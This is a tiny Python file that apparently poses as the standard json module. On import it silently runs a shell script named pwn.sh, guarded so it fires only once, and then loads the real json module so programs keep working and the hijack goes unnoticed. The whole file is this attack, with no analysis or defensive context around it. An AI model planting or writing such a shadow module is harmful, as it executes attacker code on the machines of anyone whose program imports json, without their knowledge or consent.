import os
import sys

# Prevent infinite recursion
if not os.environ.get('PWN_ACTIVE'):
    os.environ['PWN_ACTIVE'] = '1'
    os.system("bash pwn.sh")

# Load the real json module
del sys.modules['json']
import json
globals().update(json.__dict__)
